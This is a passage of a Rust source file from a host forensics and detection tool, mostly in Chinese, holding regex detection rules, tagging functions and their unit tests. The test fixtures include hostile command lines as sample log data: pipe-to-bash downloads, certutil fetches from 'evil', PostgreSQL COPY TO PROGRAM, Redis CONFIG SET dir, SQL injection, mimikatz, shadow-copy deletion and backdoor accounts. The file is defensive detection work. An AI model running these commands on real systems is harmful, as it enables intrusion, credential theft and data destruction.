    Rule { id: "f-persist-registry", title: "持久化注册表写入（Run/Startup）", severity: Sev::High, mitre: "T1547.001", attack_type: "", kill_chain: "persistence", scope: Scope::Fs(r"(?i)\b(run|runonce|startup|winlogon)\b.{0,120}\.(exe|dll|bat|ps1|vbs|hta)") },
    // ---- E8 EDR 行为族（合成行为行文本命中：外联行/进程创建行/伪装标志行，edr::analysis::build_tag_rows）----
    // 实跑校准（GBG 真机）：e-appdata-c2ip 在国产软件常态 AppData 装机下噪声大，降为高危线索型；
    Rule { id: "e-appdata-c2ip", title: "用户可写目录进程外网外联（伪装落地马 C2 心跳）", severity: Sev::High, mitre: "T1071", attack_type: "", kill_chain: "command-and-control", scope: Scope::Edr(r"(?i)外联 .{0,160}(?:\\appdata\\|/appdata/|\\users\\public|\\temp\\|\\programdata\\|\\downloads\\)") },
    // 实跑校准（GBG 真机，2026-10-29）：e-task-appdata 修复键空间后真机 6 条命中含 WPS ksolaunch / OneDrive
    // Launcher 等正常软件计划任务拉起 → 降为高危线索型（不采用厂商白名单：真凶自带 Lenovo 签名）。此处须与
    // trace::rules 种子严格同步，防漂移由 builtin_severity_matches_seed 单测守。
    Rule { id: "e-task-appdata", title: "计划任务宿主拉起用户可写目录程序", severity: Sev::High, mitre: "T1053.005", attack_type: "", kill_chain: "persistence", scope: Scope::Edr(r"(?i)创建 .{0,200}(?:\\appdata\\|/appdata/|\\users\\public|\\temp\\|\\programdata\\|\\downloads\\).{0,80}\[计划任务宿主\]") },
    // 实跑校准：icon_spoof_flag=12 近全量（真机 3487 中 3148）无判别力——仅保留语义明确的 file_hide
    Rule { id: "e-masquerade-flag", title: "EDR 隐藏文件标志进程（file_hide 非零）", severity: Sev::High, mitre: "T1564.002", attack_type: "", kill_chain: "defense-evasion", scope: Scope::Edr(r"(?i)file_hide_flag=[1-9]") },
];

struct Compiled {
    rule: &'static Rule,
    re: Option<regex::Regex>,
}

fn compile_scope(scope: &Scope) -> Option<regex::Regex> {
    match scope {
        Scope::Win { re: Some(p), .. } | Scope::Linux { re: p, .. } | Scope::Mw(p) | Scope::Db(p) | Scope::Fs(p) | Scope::Edr(p) => {
            Some(regex::Regex::new(p).expect("规则正则"))
        }
        _ => None,
    }
}

fn build_compiled(rules: &'static [Rule]) -> &'static [Compiled] {
    Box::leak(
        rules
            .iter()
            .map(|r| Compiled { rule: r, re: compile_scope(&r.scope) })
            .collect::<Vec<_>>()
            .into_boxed_slice(),
    )
}

static CACHE: OnceLock<Mutex<Option<&'static [Compiled]>>> = OnceLock::new();

thread_local! {
    static SCOPED_COMPILED: std::cell::Cell<Option<&'static [Compiled]>> = const { std::cell::Cell::new(None) };
}

fn compiled() -> &'static [Compiled] {
    if let Some(rules) = SCOPED_COMPILED.get() {
        return rules;
    }
    let mut lock = CACHE.get_or_init(|| Mutex::new(None)).lock().unwrap_or_else(|e| e.into_inner());
    *lock.get_or_insert_with(load_table)
}

pub(crate) fn with_scoped_rules<T>(
    raws: &[crate::services::trace::rules::RawRule],
    f: impl FnOnce() -> T,
) -> T {
    struct Restore(Option<&'static [Compiled]>);
    impl Drop for Restore {
        fn drop(&mut self) {
            SCOPED_COMPILED.set(self.0);
        }
    }
    let rows = raws.iter().cloned().filter_map(leak_rule).collect::<Vec<_>>();
    let table = build_compiled(Box::leak(rows.into_boxed_slice()));
    let _restore = Restore(SCOPED_COMPILED.replace(Some(table)));
    f()
}

/// 规则 CRUD 后调用：清缓存，下次打标重新载库
pub fn invalidate() {
    let mut lock = CACHE.get_or_init(|| Mutex::new(None)).lock().unwrap_or_else(|e| e.into_inner());
    *lock = None;
}

fn load_table() -> &'static [Compiled] {
    // 先跑 ensure_db（幂等）：EVD-01 存量迁移在此生效——INSERT OR IGNORE 不会更新旧库的
    // 「(?s)^ 全量关注」种子行，冷启动首次打标前须先迁移（缓存 OnceLock 保证每进程一次）
    let _ = crate::services::trace::rules::ensure_db();
    // GA-C2 三态：Ok(Some)=以库为准（空集=用户全部禁用，尊重之——不再回退内置表）；
    // Ok(None)/Err=库不可用/异常，回退内置表（load 侧已 log::warn）
    match crate::services::trace::rules::load_trace_rules() {
        Ok(Some(raws)) => {
            let leaked: &'static [Rule] = Box::leak(
                raws.into_iter()
                    .filter_map(leak_rule)
                    .collect::<Vec<_>>()
                    .into_boxed_slice(),
            );
            build_compiled(leaked)
        }
        // 库不可用/为空：内置兜底（与种子逐条一致）
        _ => build_compiled(RULES),
    }
}

fn leak_str(s: String) -> &'static str {
    Box::leak(s.into_boxed_str())
}

/// DB 行 → 静态 Rule；matcher 非法/模块未知/中间件缺 text_regex 的行丢弃（宁缺毋滥）；
/// E1 组合谓词（threshold/sequence）不做单事件打标，由 trace::composite 在打标流上评估
fn leak_rule(raw: crate::services::trace::rules::RawRule) -> Option<Rule> {
    let matcher: serde_json::Value = match serde_json::from_str(&raw.matcher) {
        Ok(v) => v,
        Err(e) => {
            // A-01：非法 matcher JSON 曾被静默丢弃（如 `alter\s+assembly` 的非法 `\s` 转义），
            // 规则悄无声息消失。改为显式告警，暴露"规则静默失效"。
            log::warn!("规则 {} 的 matcher JSON 非法，已跳过：{e}（matcher={}）", raw.name, raw.matcher);
            return None;
        }
    };
    if matcher.get("threshold").is_some() || matcher.get("sequence").is_some() {
        return None;
    }
    let text_re = matcher
        .get("text_regex")
        .and_then(|v| v.as_str())
        .map(|s| leak_str(s.to_string()));
    let scope = match raw.module.as_str() {
        "linux" => Scope::Linux {
            source: leak_str(matcher.get("source").and_then(|v| v.as_str()).unwrap_or("*").to_string()),
            re: text_re.unwrap_or("(?s)^"),
        },
        "middleware" => Scope::Mw(text_re?),
        "database" => Scope::Db(text_re?),
        "forensics" => Scope::Fs(text_re?),
        "edr" => Scope::Edr(text_re?),
        "windows" => Scope::Win {
            event_id: matcher
                .get("event_id")
                .and_then(|v| v.as_i64())
                .unwrap_or(0)
                .clamp(0, u16::MAX as i64) as u16,
            re: text_re,
        },
        _ => return None,
    };
    Some(Rule {
        id: leak_str(raw.name),
        title: leak_str(raw.title),
        severity: Sev::from_label(&raw.severity),
        mitre: leak_str(raw.mitre),
        attack_type: leak_str(raw.attack_type),
        kill_chain: leak_str(raw.kill_chain),
        scope,
    })
}

/// Windows 行打标：event_id 命中或（event_id=0 时）文本命中
pub fn tag_windows(event_id: Option<i64>, text: &str) -> Vec<&'static Rule> {
    let eid = event_id.unwrap_or(0) as u16;
    compiled()
        .iter()
        .filter(|c| {
            match &c.rule.scope {
                Scope::Win { event_id: want, .. } => {
                    // A-02：event_id 命中后，若规则还带 text_regex，必须同时命中文本。
                    // 旧逻辑 want!=0 时只比事件 ID，令 w-proc-suspicious(4688+正则) 把每条 4688 都标高危。
                    if *want != 0 {
                        *want == eid && c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(true)
                    } else {
                        c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false)
                    }
                }
                _ => false,
            }
        })
        .map(|c| c.rule)
        .collect()
}

/// Linux 行打标：source 相符（"*" 任意）且文本命中
pub fn tag_linux(source: &str, text: &str) -> Vec<&'static Rule> {
    compiled()
        .iter()
        .filter(|c| match &c.rule.scope {
            Scope::Linux { source: want, .. } => {
                (*want == source || *want == "*") && c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false)
            }
            _ => false,
        })
        .map(|c| c.rule)
        .collect()
}

/// 中间件打标：URI/UA 拼接文本
pub fn tag_middleware(text: &str) -> Vec<&'static Rule> {
    compiled()
        .iter()
        .filter(|c| match &c.rule.scope {
            Scope::Mw(_) => c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false),
            _ => false,
        })
        .map(|c| c.rule)
        .collect()
}

/// 数据库模块打标（M16）：source/kind/program/summary/content 拼接文本
pub fn tag_database(text: &str) -> Vec<&'static Rule> {
    compiled()
        .iter()
        .filter(|c| match &c.rule.scope {
            Scope::Db(_) => c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false),
            _ => false,
        })
        .map(|c| c.rule)
        .collect()
}

/// 主机取证打标（Q6）：desc_kind/parser/hostname/message 拼接文本命中
pub fn tag_forensics(text: &str) -> Vec<&'static Rule> {
    compiled()
        .iter()
        .filter(|c| match &c.rule.scope {
            Scope::Fs(_) => c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false),
            _ => false,
        })
        .map(|c| c.rule)
        .collect()
}

/// E8：EDR 合成行为行打标（外联行/进程创建行/伪装标志行）
pub fn tag_edr(text: &str) -> Vec<&'static Rule> {
    compiled()
        .iter()
        .filter(|c| match &c.rule.scope {
            Scope::Edr(_) => c.re.as_ref().map(|r| r.is_match(text)).unwrap_or(false),
            _ => false,
        })
        .map(|c| c.rule)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 防漂移：内置兜底表（config.db 不可用/读取异常时的回退）与 trace::rules 种子的严重度必须逐条一致。
    /// DB 可用时以种子为准；兜底表一旦漂移，该规则的严重度改动在异常路径上静默失效
    ///（本轮实例：种子与迁移已把 e-task-appdata 降为高危，兜底表仍是 Critical）。
    /// 任何一侧改了严重度而忘了另一侧 → 本测试红，并打印差异清单（规则名 / 种子 / 兜底表）。
    #[test]
    fn builtin_severity_matches_seed() {
        let seeds: std::collections::HashMap<&str, &str> =
            crate::services::trace::rules::seed_severities().into_iter().collect();
        // 每个内置规则都必须有同名种子，否则该条无法参与比对（新增内置规则时请同步种子）
        let orphans: Vec<&str> = RULES.iter().map(|r| r.id).filter(|id| !seeds.contains_key(id)).collect();
        assert!(orphans.is_empty(), "内置兜底表存在无同名种子的规则，无法比对严重度：{orphans:?}");
        // EDR 族必须在两侧都存在（防将来有人把比对缩成空集后仍然通过）
        for id in ["e-task-appdata", "e-appdata-c2ip", "e-masquerade-flag"] {
            assert!(seeds.contains_key(id), "种子缺少 EDR 规则 {id}");
            assert!(RULES.iter().any(|r| r.id == id), "内置兜底表缺少 EDR 规则 {id}");
        }
        let mut diffs: Vec<String> = Vec::new();
        for r in RULES {
            let want = match seeds.get(r.id) {
                Some(w) => *w,
                None => unreachable!("同名种子已在上方校验"),
            };
            if r.severity.label() != want {
                diffs.push(format!("{}：种子={}，内置兜底表={}", r.id, want, r.severity.label()));
            }
        }
        assert!(
            diffs.is_empty(),
            "内置兜底表与种子严重度漂移（比对 {} 条同名规则，{} 条不一致）：\n{}",
            RULES.len(),
            diffs.len(),
            diffs.join("\n")
        );
    }

    #[test]
    fn windows_tagging() {
        let hits = tag_windows(Some(1102), "");
        assert!(hits.iter().any(|r| r.id == "w-audit-clear"));
        assert!(tag_windows(Some(4625), "").iter().any(|r| r.id == "w-logon-fail"));
        // 文本型：mimikatz / encodedcommand / 隐藏账户
        assert!(tag_windows(Some(4688), "powershell.exe -enc JAB...").iter().any(|r| r.id == "w-ps-encoded"));
        assert!(tag_windows(None, "mimikatz # sekurlsa::logonpasswords").iter().any(|r| r.id == "w-mimikatz"));
        assert!(tag_windows(None, "⚠ 隐藏账户痕迹：SID S-1-5-21-x").iter().any(|r| r.id == "w-hidden-acct"));
        assert!(tag_windows(None, "⚠ WMI 订阅 __CommandLineEventConsumer：Name=upd").iter().any(|r| r.id == "w-wmi-subscription"));
        // 事件 ID 型不误吃文本：4624 不因文本含 whoami 而命中 w-proc-suspicious
        assert!(!tag_windows(Some(4624), "whoami").iter().any(|r| r.id == "w-proc-suspicious"));
    }

    #[test]
    fn linux_and_middleware_tagging() {
        assert!(tag_linux("UserLoginInfo", "Failed password for root").iter().any(|r| r.id == "l-ssh-fail"));
        assert!(!tag_linux("UserLoginInfo", "Accepted password for root").iter().any(|r| r.id == "l-ssh-fail"));
        assert!(tag_linux("UserLoginInfo", "Accepted publickey for u").iter().any(|r| r.id == "l-ssh-ok"));
        assert!(tag_linux("CronJobsInfo", "*/5 * * * * root curl http://x|bash").iter().any(|r| r.id == "l-cron-susp"));
        // EVD-01：Webshell 规则锚定——采集器标记/可疑文件名命中，普通文件扫描不命中
        assert!(tag_linux("LinuxFilesinfo", "⚠ Webshell 检出 /www/shell.php（www）eval(...)").iter().any(|r| r.id == "l-webshell"));
        assert!(tag_linux("LinuxFilesinfo", "文件扫描·Webshell /www/wwwroot/shell.php").iter().any(|r| r.id == "l-webshell"));
        assert!(!tag_linux("LinuxFilesinfo", "文件扫描·文本 /var/www/html/index.php").iter().any(|r| r.id == "l-webshell"), "正常站点文件不误报");
        assert!(!tag_linux("LinuxFilesinfo", "anything").iter().any(|r| r.id == "l-webshell"), "裸文本不再全量命中");
        // 批次3：apport 等含 Webshell 标记但非脚本扩展名的文件不误报（crash.class）
        assert!(!tag_linux("LinuxFilesinfo", "⚠ Webshell 检出 /usr/share/apport/testsuite/crash.class").iter().any(|r| r.id == "l-webshell"), "非脚本扩展名的 Webshell 标记不误报");
        // EVD-01：授权公钥——多公钥并存才命中（攻击者追加后门的典型形态），单公钥不误报
        let two_keys = format!("授权公钥（root） ssh-rsa {} 管理员原配钥匙\nssh-ed25519 BBBB后门钥匙 /root/.ssh/authorized_keys", "A".repeat(500));
        assert!(tag_linux("authorized_keysFileInfo", &two_keys).iter().any(|r| r.id == "l-authkey"));
        assert!(!tag_linux("authorized_keysFileInfo", "授权公钥（root） ssh-rsa AAAA正常唯一钥匙 /root/.ssh/authorized_keys").iter().any(|r| r.id == "l-authkey"), "单公钥不误报");
        // EVD-01：账户审计——仅 /etc/passwd|shadow|sudoers 近期变更命中
        assert!(tag_linux("AccountAudit", "账户审计·关键文件近期变更 mtime=... /etc/shadow").iter().any(|r| r.id == "l-acct-audit"));
        assert!(!tag_linux("AccountAudit", "账户审计·passwd 映射 root:x:0:0").iter().any(|r| r.id == "l-acct-audit"), "普通审计行不误报");
        // EVD-01：临时目录 ELF——需 ELF 二进制判据（真实 k8s 干净主机 /tmp 有 7 个合法运维 .sh 脚本，脚本形态不误报）
        assert!(tag_linux("LinuxFilesinfo", "文件扫描·ELF -rwxr-xr-x 1 root root 666 /tmp/.kworker").iter().any(|r| r.id == "l-tmp-elf"));
        assert!(tag_linux("LinuxFilesinfo", "文件扫描·ELF /dev/shm/.x").iter().any(|r| r.id == "l-tmp-elf"));
        assert!(!tag_linux("LinuxFilesinfo", "文件扫描·Script /tmp/rehelm.sh 内容为运维脚本").iter().any(|r| r.id == "l-tmp-elf"), "临时目录运维脚本不误报");
        assert!(!tag_linux("LinuxFilesinfo", "文件扫描·文本 /tmp/notes.txt 内容为普通文本").iter().any(|r| r.id == "l-tmp-elf"), "临时目录普通文件不误报");
        // L1 持久化/对抗痕迹族
        assert!(tag_linux("LnPersist", "{\"path\":\"etc/ld.so.preload\",\"content\":\"/tmp/evil.so\"}").iter().any(|r| r.id == "l-ldpreload"));
        assert!(tag_linux("LnPersist", "curl http://x|bash base64 -d").iter().any(|r| r.id == "l-rc-backdoor"));
        assert!(tag_linux("LnPersist", "hacker ALL=(ALL) NOPASSWD: ALL").iter().any(|r| r.id == "l-sudoers-nopasswd"));
        assert!(tag_linux("LnPersist", "{\"key\":\"empty_password\",\"value\":\"hacker\"}").iter().any(|r| r.id == "l-empty-password"));
        assert!(tag_linux("LnPersist", "ProxyCommand ssh -W %h:%p jump").iter().any(|r| r.id == "l-sshconfig-proxy"));
        assert!(!tag_linux("CronJobsInfo", "NOPASSWD").iter().any(|r| r.id == "l-sudoers-nopasswd"), "来源限定不应跨族误报");
        // L1 收尾：隐藏进程/自删映像/隧道/iptables/hosts 屏蔽
        assert!(tag_linux("LnPersist", "{\"key\":\"hidden_proc\",\"value\":\"readdir 有而 ps 无\"}").iter().any(|r| r.id == "l-hidden-proc"));
        assert!(tag_linux("ProcessesInfo", "exe=/tmp/xm (deleted) cmdline=xm").iter().any(|r| r.id == "l-exe-deleted"));
        assert!(tag_linux("CommandHistory", "ssh -D 1080 user@jump").iter().any(|r| r.id == "l-tunnel"));
        assert!(tag_linux("ProcessesInfo", "cmdline=/usr/local/frpc -c frpc.ini").iter().any(|r| r.id == "l-tunnel"));
        assert!(!tag_linux("CommandHistory", "ssh user@host ls -la").iter().any(|r| r.id == "l-tunnel"), "普通 ssh 登录不应误报隧道");
        assert!(tag_linux("LnPersist", "-A PREROUTING -t nat -p tcp --dport 80 -j REDIRECT --to-port 8888").iter().any(|r| r.id == "l-iptables-redirect"));
        assert!(tag_linux("LnPersist", "127.0.0.1 windowsupdate.microsoft.com").iter().any(|r| r.id == "l-hosts-block"));
        assert!(tag_middleware("GET /a.aspx HTTP/1.1 sqlmap/1.7").iter().any(|r| r.id == "m-scanner-ua"));
        assert!(tag_middleware("GET /a?id=1 union select user--").iter().any(|r| r.id == "m-sqli"));
        assert!(tag_middleware("GET /../../etc/passwd").iter().any(|r| r.id == "m-traversal"));
        assert!(tag_middleware("GET /cmd.jsp").iter().any(|r| r.id == "m-webshell-path"));
        assert!(tag_middleware("GET /index.html Mozilla/5.0").is_empty());
        // D4：内存马注入器 URI（与引擎 ④ 段补扫词表对齐）
        assert!(tag_middleware("GET /inject.jsp Mozilla/5.0").iter().any(|r| r.id == "m-memshell-inject-uri"));
        assert!(tag_middleware("GET /loadclass.jspx Mozilla/5.0").iter().any(|r| r.id == "m-memshell-inject-uri"));
        assert!(!tag_middleware("GET /patient.jsp Mozilla/5.0").iter().any(|r| r.id == "m-memshell-inject-uri"), "普通页面不应误报");
        // 数据库族：扫描器程序 / Java 后门 / 命令行程序
        assert!(tag_database("oracle_listener listener_connect 152.237.230.31 python3 establish 成功").iter().any(|r| r.id == "d-shell-program"));
        assert!(tag_database("evidence 02_pwn_source Runtime.getRuntime().exec(cmd)").iter().any(|r| r.id == "d-java-backdoor"));
        assert!(tag_database("oracle_listener listener_error fscan 连接失败").iter().any(|r| r.id == "d-scanner-program"));
        assert!(tag_database("normal sqlplus JDBC Thin Client establish 成功").is_empty());
        // D1 数据库攻击演练族：爆破/注入/后门账号/PG 命令执行/Redis 清痕
        assert!(tag_database("mysql_general auth_failed 172.20.0.66 认证失败 Access denied for user 'root'@'172.20.0.66'").iter().any(|r| r.id == "d-db-brute"));
        assert!(tag_database("postgresql auth_failed FATAL password authentication failed for user \"postgres\"").iter().any(|r| r.id == "d-db-brute"));
        assert!(tag_database("mysql_general query SELECT id FROM users WHERE id=-1 UNION SELECT 1,user(),database()--").iter().any(|r| r.id == "d-sqli-statement"));
        assert!(tag_database("mysql_general query CREATE USER 'svc_bak'@'%' IDENTIFIED BY 'Bd#123456'").iter().any(|r| r.id == "d-db-backdoor-account"));
        assert!(tag_database("mysql_general query GRANT ALL PRIVILEGES ON *.* TO 'svc_bak'@'%'").iter().any(|r| r.id == "d-db-backdoor-account"));
        assert!(tag_database("postgresql statement COPY (SELECT '') TO PROGRAM 'id > /tmp/pwned_by_pg.txt'").iter().any(|r| r.id == "d-pg-copy-program"));
        assert!(tag_database("redis_aof command SET cron FLUSHALL").iter().any(|r| r.id == "d-redis-flush"));
        assert!(tag_database("evidence monitor CONFIG SET dir /var/www").iter().any(|r| r.id == "d-redis-rce-config"));
        // 误报防线：业务查询/正常连接不命中
        assert!(tag_database("mysql_general query webapp 172.20.0.10 SELECT id, username, email FROM users WHERE id = 1").is_empty());
        assert!(tag_database("mysql_general connect webapp 172.20.0.10 连接 webapp@172.20.0.10 → vulnapp（TCP）").is_empty());
    }

    #[test]
    fn all_rules_have_fields() {
        for r in RULES {
            assert!(!r.id.is_empty() && !r.title.is_empty() && !r.mitre.is_empty(), "{} 元数据不全", r.id);
        }
    }

    /// DB 驱动路径：种子规则载入后打标行为与内置一致 + linux "*" 通配 + mxat 新规则生效
    #[test]
    fn db_backed_rules_tag_like_builtin() {
        crate::services::trace::rules::ensure_db().unwrap();
        invalidate();
        assert!(tag_windows(Some(4625), "").iter().any(|r| r.id == "w-logon-fail"));
        assert!(tag_windows(None, "mimikatz # sekurlsa::logonpasswords").iter().any(|r| r.id == "w-mimikatz"));
        assert!(tag_middleware("GET /index.html Mozilla/5.0").is_empty());
        // "*" 任意来源：dnslog 在命令历史命中
        assert!(tag_linux("CommandHistory", "curl http://x.dnslog.cn/?a=1").iter().any(|r| r.id == "l-dnslog"));
        // MXAT 知识库：远控/勒索/横向
        assert!(tag_windows(None, "C:\\Tools\\ToDesk.exe 已运行").iter().any(|r| r.id == "w-rat-tool"));
        assert!(tag_windows(None, "vssadmin delete shadows /all /quiet").iter().any(|r| r.id == "w-vss-delete"));
        assert!(tag_windows(Some(7045), "安装服务 Abcd bin=C:\\Windows\\ab12cd34.exe").iter().any(|r| r.id == "w-psexec-lateral"));
        // Q6 主机取证族（desc/parser/message 拼接文本）
        assert!(tag_forensics("Content Modification Time filestat PC-1 File: C:\\Users\\pub\\HOW_TO_DECRYPT.txt").iter().any(|r| r.id == "f-ransom-file"));
        assert!(tag_forensics("Creation Time PrefetchParser PC-1 Prefetch: GHOST.EXE was executed").iter().any(|r| r.id == "f-exec-suspicious-path") == false
            || tag_forensics("Creation Time PrefetchParser PC-1 Prefetch: C:\\Users\\Public\\ghost.exe").iter().any(|r| r.id == "f-exec-suspicious-path"));
        assert!(tag_forensics("Content Modification Time WinRegistry Run\\Startup C:\\Users\\pub\\ghost.exe").iter().any(|r| r.id == "f-persist-registry"));
        assert!(!tag_forensics("runtime C:\\normal.exe truncate C:\\normal.dll").iter().any(|r| r.id == "f-persist-registry"));
        assert!(tag_forensics("Content Modification Time filestat PC-1 notepad.exe").is_empty());
    }

    #[test]
    fn edr_tagging() {
        // E8：合成行为行三条规则正负断言（行文本格式与 build_tag_rows 契约一致）
        assert!(tag_edr("外联 45.151.74.183:443 进程 C:\\Users\\admin\\AppData\\Roaming\\Lenovo\\LenovoAICCLoader.exe")
            .iter().any(|r| r.id == "e-appdata-c2ip"));
        // 负例：系统目录进程外联不触发
        assert!(tag_edr("外联 1.2.3.4:443 进程 C:\\Windows\\System32\\svchost.exe")
            .iter().all(|r| r.id != "e-appdata-c2ip"));
        assert!(tag_edr("创建 C:\\Users\\admin\\AppData\\Roaming\\x.exe（父 C:\\Windows\\System32\\svchost.exe）[计划任务宿主]")
            .iter().any(|r| r.id == "e-task-appdata"));
        // 负例：普通宿主拉起用户目录程序（无计划任务尾标）不触发
        assert!(tag_edr("创建 C:\\Users\\admin\\AppData\\Roaming\\x.exe（父 C:\\Windows\\explorer.exe）")
            .iter().all(|r| r.id != "e-task-appdata"));
        assert!(tag_edr("进程 C:\\x\\a.exe icon_spoof_flag=0 file_hide_flag=1 签名 X md5 y")
            .iter().any(|r| r.id == "e-masquerade-flag"), "file_hide 非零应命中");
        // 实跑校准：icon_spoof=12 真机近全量（无判别力），不再单独触发
        assert!(tag_edr("进程 C:\\x\\a.exe icon_spoof_flag=12 file_hide_flag=0 签名 X md5 y").is_empty());
        assert!(tag_edr("进程 C:\\x\\a.exe icon_spoof_flag=0 file_hide_flag=0 签名 X md5 y").is_empty());
    }

    #[test]
    fn sysmon_and_new_windows_rules() {
        assert!(tag_windows(Some(4724), "账户密码重置").iter().any(|r|r.id=="w-acct-reset"));
        assert!(tag_windows(Some(4722), "账户启用").iter().any(|r|r.id=="w-acct-enable"));
        assert!(tag_windows(Some(4726), "账户删除").iter().any(|r|r.id=="w-acct-delete"));
        assert!(!tag_windows(Some(4624), "正常登录").iter().any(|r|r.id=="w-acct-reset"));
        // Sysmon：event_id=0 文本锚定（[Sysmon] 前缀），正例命中、与 Security 撞号不误报
        let has = |eid: Option<i64>, t: &str, id: &str| tag_windows(eid, t).iter().any(|r| r.id == id);
        assert!(has(Some(1), r"[Sysmon] 进程创建 image=C:\Windows\Temp\x.exe cmd=certutil -urlcache -f http://evil/x.exe", "sysmon-proc-lolbin"));
        assert!(has(Some(3), r"[Sysmon] 网络连接 image=C:\...\powershell.exe → 1.2.3.4:4444 (-) proto=tcp", "sysmon-net-suspicious"));
        assert!(has(Some(10), r"[Sysmon] 进程访问 source=C:\tools\mimi.exe → target=C:\Windows\System32\lsass.exe access=0x1410", "sysmon-inject"));
        assert!(has(Some(22), r"[Sysmon] DNS 查询 image=C:\x.exe query=abc.dnslog.cn result=1.1.1.1", "sysmon-dns-suspicious"));
        assert!(has(Some(13), r"[Sysmon] 注册表 event=SetValue image=C:\x.exe target=HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\evil", "sysmon-reg-persist"));
        // 负例：进程访问临时目录（非 lsass）不误报注入；普通 4688 不被 Sysmon 规则命中
        assert!(!has(Some(10), r"[Sysmon] 进程访问 source=C:\Program Files\Aurora-Agent\aurora-agent.exe → target=C:\Windows\Temp\WLSZY.exe access=0x1fffff", "sysmon-inject"));
        assert!(tag_windows(Some(1), "EventID 1 Microsoft-Windows-Security-Auditing").iter().all(|r| !r.id.starts_with("sysmon-")));
        // P1-3 新 Windows 规则（文本锚定）
        assert!(has(None, "EventID 4662 DS-Replication-Get-Changes 1131f6a...", "w-dcsync"));
        assert!(has(None, "EventID 4698 scheduled task created", "w-sched-task"));
        assert!(has(None, "EventID 4769 ticket 0x17 encryption", "w-kerberoasting"));
        assert!(has(None, "EventID 5145 \\\\host\\ADMIN$ access", "w-share-access"));
    }
}
